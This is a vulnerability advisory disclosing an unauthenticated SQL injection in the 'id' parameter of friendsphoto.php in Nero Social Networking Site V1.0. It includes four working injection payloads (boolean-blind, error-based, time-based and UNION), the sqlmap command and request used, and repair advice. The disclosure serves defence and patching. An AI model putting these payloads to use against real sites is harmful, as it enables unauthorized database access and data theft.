# Nero Social Networking Site V1.0 friendsphoto.php SQL injection

# NAME OF AFFECTED PRODUCT(S)

- Nero Social Networking Site

## Vendor Homepage

- [Nero Social Networking Site In PHP With Source Code - Source Code & Projects](https://code-projects.org/nero-social-networking-site-in-php-with-source-code/)

# AFFECTED AND/OR FIXED VERSION(S)

## submitter

- yangzhanpeng

## VERSION(S)

- V1.0

## Software Link

- [Nero Social Networking Site In PHP With Source Code - Source Code & Projects](https://code-projects.org/nero-social-networking-site-in-php-with-source-code/)

# PROBLEM TYPE

## Vulnerability Type

- SQL injection

## Root Cause

- A SQL injection vulnerability was found in the 'friendsphoto.php' file of the 'Nero Social Networking Site' project. The reason for this issue is that attackers inject malicious code from the parameter "id" and use it directly in SQL queries without the need for appropriate cleaning or validation. This allows attackers to forge input values, thereby manipulating SQL queries and performing unauthorized operations.

## Impact

- Attackers can exploit this SQL injection vulnerability to achieve unauthorized database access, sensitive data leakage, data tampering, comprehensive system control, and even service interruption, posing a serious threat to system security and business continuity.

# DESCRIPTION

- During the security review of "Nero Social Networking Site", discovered a critical SQL injection vulnerability in the "friendsphoto.php" file. This vulnerability stems from insufficient user input validation of the 'id' parameter, allowing attackers to inject malicious SQL queries. Therefore, attackers can gain unauthorized access to databases, modify or delete data, and access sensitive information. Immediate remedial measures are needed to ensure system security and protect data integrity.

# No login or authorization is required to exploit this vulnerability

# Vulnerability details and POC

## Vulnerability type:

- time-based blind
- boolean-based blind
- error-based
- UNION query

## Vulnerability location:

- 'id' parameter

## Payload:

```
Parameter: #1* (URI)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause (subquery - comment)
    Payload: http://10.151.166.165:8833/friendsphoto.php?id=1' AND 5994=(SELECT (CASE WHEN (5994=5994) THEN 5994 ELSE (SELECT 4974 UNION SELECT 7382) END))-- -
    Vector: AND [RANDNUM]=(SELECT (CASE WHEN ([INFERENCE]) THEN [RANDNUM] ELSE (SELECT [RANDNUM1] UNION SELECT [RANDNUM2]) END))[GENERIC_SQL_COMMENT]

    Type: error-based
    Title: MySQL >= 5.6 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (GTID_SUBSET)
    Payload: http://10.151.166.165:8833/friendsphoto.php?id=1' AND GTID_SUBSET(CONCAT(0x716a626a71,(SELECT (ELT(7762=7762,1))),0x716b766271),7762)-- Ldbd
    Vector: AND GTID_SUBSET(CONCAT('[DELIMITER_START]',([QUERY]),'[DELIMITER_STOP]'),[RANDNUM])

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: http://10.151.166.165:8833/friendsphoto.php?id=1' AND (SELECT 6298 FROM (SELECT(SLEEP(5)))iHhj)-- yLpB
    Vector: AND (SELECT [RANDNUM] FROM (SELECT(SLEEP([SLEEPTIME]-(IF([INFERENCE],0,[SLEEPTIME])))))[RANDSTR])

    Type: UNION query
    Title: Generic UNION query (NULL) - 25 columns
    Payload: http://10.151.166.165:8833/friendsphoto.php?id=1' UNION ALL SELECT CONCAT(0x716a626a71,0x76434a625a656f447246736e636b744f506e645442566f76536c5070556f77554552726349635571,0x716b766271),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -
    Vector:  UNION ALL SELECT [QUERY],NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -
```

![image-20251010174204189](assets/image-20251010174204189.png)

## The following are screenshots of some specific information obtained from testing and running with the sqlmap tool:

```
python sqlmap.py -r data.txt --dbs -v 3 --batch --level 5
//data.txt
GET /friendsphoto.php?id=1* HTTP/1.1
Host: 10.151.166.165:8833
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Cookie: PHPSESSID=cue2e5rm8mh7j88pii3sqb6k30
Connection: keep-alive
```

# Attack results

![image-20251010174226316](assets/image-20251010174226316.png)

# Suggested repair



1. **Use prepared statements and parameter binding:** Preparing statements can prevent SQL injection as they separate SQL code from user input data. When using prepare statements, the value entered by the user is treated as pure data and will not be interpreted as SQL code.
2. **Input validation and filtering:** Strictly validate and filter user input data to ensure it conforms to the expected format.
3. **Minimize database user permissions:** Ensure that the account used to connect to the database has the minimum necessary permissions. Avoid using accounts with advanced permissions (such as' root 'or' admin ') for daily operations.
4. **Regular security audits:** Regularly conduct code and system security audits to promptly identify and fix potential security vulnerabilities.